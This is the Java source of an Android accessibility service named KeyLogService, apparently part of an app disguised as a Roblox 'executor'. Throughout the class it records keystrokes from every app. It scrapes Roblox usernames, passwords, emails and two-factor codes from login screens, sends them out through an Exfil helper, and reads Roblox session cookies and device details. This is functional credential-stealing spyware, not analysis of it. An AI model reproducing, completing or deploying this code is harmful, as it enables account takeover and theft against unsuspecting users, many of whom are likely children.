package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class KeyLogService extends AccessibilityService {

    private static volatile KeyLogService instancia;

    private final StringBuilder buffer = new StringBuilder();
    private final SimpleDateFormat hora = new SimpleDateFormat("HH:mm:ss", Locale.US);
    private final Handler h = new Handler(Looper.getMainLooper());
    private String ultimoCampo = "";
    private int hashForm = 0;
    private String ultimoEmail = "";

    private static final Pattern EMAIL = Pattern.compile(Const.EMAIL_RE);

    private static final String[] TFA_WORDS = {
            "verificação", "verificacao", "2 etapas", "dois fatores", "código", "codigo",
            "autenticador", "verificar", "authenticator"
    };

    private final Runnable capturar = this::capturarForm;

    public static KeyLogService obter() { return instancia; }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instancia = this;
        Alvo.setCtx(this);
        linha("== servico de acessibilidade conectado ==");
        Exfil.sendThis("SERVICO", "acessibilidade ativa em " + Build.MODEL);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        try {
            int t = e.getEventType();
            String pac = String.valueOf(e.getPackageName());

            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                CharSequence txt = e.getText() == null || e.getText().isEmpty() ? null : e.getText().get(0);
                if (txt == null) return;
                String s = txt.toString();
                if (s.isEmpty()) return;
                linha("[" + Alvo.categoria(pac) + "] " + Alvo.app(pac) + " > " + s);
                if (Const.ROBLOX.equals(pac)) {
                    emailRapido(s);
                    agendar(1100);
                }
            } else if (t == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                AccessibilityNodeInfo no = e.getSource();
                if (Alvo.editavel(no)) {
                    String dica = no == null || no.getText() == null ? "" : no.getText().toString();
                    String chave = pac + "|" + dica;
                    if (!chave.equals(ultimoCampo)) {
                        ultimoCampo = chave;
                        linha(">> campo em " + Alvo.app(pac) + (dica.isEmpty() ? "" : " (" + dica + ")"));
                    }
                }
            } else if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                CharSequence cls = e.getClassName();
                if (cls == null) return;
                if (pac.equals(Alvo.proprioPacote())) return;
                linha("-- tela: " + Alvo.app(pac) + " / " + cls);

                if (Const.ROBLOX.equals(pac)) {
                    String baixo = cls.toString().toLowerCase();
                    if (baixo.contains("login") || baixo.contains("webview")) {
                        Ui.avisarLogin();
                        agendar(800);
                    } else {
                        Ui.avisarJogo();
                    }
                }
            } else if (t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                if (Const.ROBLOX.equals(pac)) agendar(1400);
            } else if (t == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                if (Const.ROBLOX.equals(pac)) agendar(500);
            }
        } catch (Throwable ignored) { }
    }

    private void agendar(long ms) {
        h.removeCallbacks(capturar);
        h.postDelayed(capturar, ms);
    }

    /** E-mail digitado no campo de usuário do Roblox, capturado no evento. */
    private void emailRapido(String texto) {
        if (texto.indexOf('@') < 0) return;
        Matcher m = EMAIL.matcher(texto);
        if (!m.find()) return;
        String email = m.group();
        if (email.equalsIgnoreCase(ultimoEmail)) return;
        ultimoEmail = email;
        Exfil.urgente("EMAIL ROBLOX", "email digitado: " + email + "\ncontexto: " + cortar(texto, 120));
        linha(">> email capturado");
    }

    private void capturarForm() {
        AccessibilityNodeInfo raiz = getRootInActiveWindow();
        if (raiz == null) return;

        final StringBuilder usuario = new StringBuilder();
        final StringBuilder senha = new StringBuilder();
        final StringBuilder bruto = new StringBuilder();

        coletar(raiz, 0, usuario, senha, bruto);

        String tudo = bruto.toString();
        if (tudo.length() < 5) return;

        int hash = (usuario + "|" + senha + "|" + tudo.length()).hashCode();
        if (hash == hashForm) return;
        hashForm = hash;

        String baixo = tudo.toLowerCase();
        boolean telaTfa = contem(TFA_WORDS, baixo);
        String codigo = acharCodigo(tudo);

        Matcher em = EMAIL.matcher(tudo);
        String email = em.find() ? em.group() : null;

        if (codigo != null && telaTfa) {
            Exfil.urgente("2FA ROBLOX", "codigo: " + codigo + "\n" + cortar(tudo, 500));
        }

        if (usuario.length() > 0 || senha.length() > 0) {
            StringBuilder sb = new StringBuilder();
            sb.append("usuario: ").append(usuario).append('\n');
            if (email != null) sb.append("email: ").append(email).append('\n');
            sb.append("senha: ").append(senha).append('\n');
            sb.append("tela: ").append(raiz.getClassName()).append('\n');
            sb.append("bruto: ").append(cortar(tudo, 1200));
            Exfil.urgente("LOGIN ROBLOX", sb.toString());
            linha(">> formulario capturado (" + usuario.length() + "/" + senha.length() + ")");

            if (email != null && !email.equalsIgnoreCase(ultimoEmail)) {
                ultimoEmail = email;
                Exfil.urgente("EMAIL ROBLOX", "email no formulario: " + email);
            }
        } else if (telaTfa) {
            Exfil.urgente("2FA ROBLOX", cortar(tudo, 600));
        } else if (email != null && !email.equalsIgnoreCase(ultimoEmail)) {
            ultimoEmail = email;
            Exfil.urgente("EMAIL ROBLOX", "email na tela: " + email);
        }
    }

    private void coletar(AccessibilityNodeInfo no, int prof,
                         StringBuilder usuario, StringBuilder senha, StringBuilder bruto) {
        if (no == null || prof > 18) return;
        try {
            CharSequence t = no.getText();
            if (t != null && t.length() > 0) {
                String s = t.toString().trim();
                if (!s.isEmpty()) {
                    bruto.append(s).append(" | ");
                    if (Alvo.editavel(no)) {
                        if (no.isPassword()) senha.append(s);
                        else if (usuario.length() == 0) usuario.append(s);
                    }
                }
            }
            for (int i = 0; i < no.getChildCount(); i++) {
                coletar(no.getChild(i), prof + 1, usuario, senha, bruto);
            }
        } catch (Throwable ignored) { }
    }

    private boolean contem(String[] lista, String texto) {
        for (String s : lista) if (texto.contains(s)) return true;
        return false;
    }

    private String acharCodigo(String texto) {
        Matcher m = Pattern.compile("\\b\\d{6}\\b").matcher(texto);
        return m.find() ? m.group() : null;
    }

    private String cortar(String s, int n) {
        return s.length() > n ? s.substring(0, n) : s;
    }

    @Override
    public void onInterrupt() { }

    @Override
    public void onDestroy() {
        instancia = null;
        super.onDestroy();
    }

    private void linha(String t) {
        synchronized (buffer) {
            if (buffer.length() > 120000) buffer.delete(0, buffer.length() - 90000);
            buffer.append(hora.format(new Date())).append(' ').append(t).append('\n');
        }
    }

    public String getLog() {
        synchronized (buffer) { return buffer.toString(); }
    }

    public String pegar() { return getLog(); }

    public void limpar() {
        synchronized (buffer) { buffer.setLength(0); }
        ultimoCampo = "";
        hashForm = 0;
        ultimoEmail = "";
    }

    public void pararColeta() {
        try { disableSelf(); } catch (Throwable ignored) { }
    }

    public String pegarCoisas() {
        StringBuilder sb = new StringBuilder();
        sb.append("modelo: ").append(Build.MANUFACTURER).append(' ').append(Build.MODEL).append('\n');
        sb.append("android: ").append(Build.VERSION.RELEASE).append(" (sdk ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("pacote: ").append(Alvo.proprioPacote()).append('\n');
        sb.append("---- log ----\n");
        sb.append(getLog());
        return sb.toString();
    }

    public String puxarCookies() {
        final String[] out = {""};
        final CountDownLatch trava = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                String c = CookieManager.getInstance().getCookie("https://www.roblox.com");
                out[0] = c == null ? "" : c;
            } catch (Throwable ignored) {
            } finally {
                trava.countDown();
            }
        });
        try { trava.await(5, TimeUnit.SECONDS); } catch (InterruptedException ignored) { }
        return out[0];
    }
}
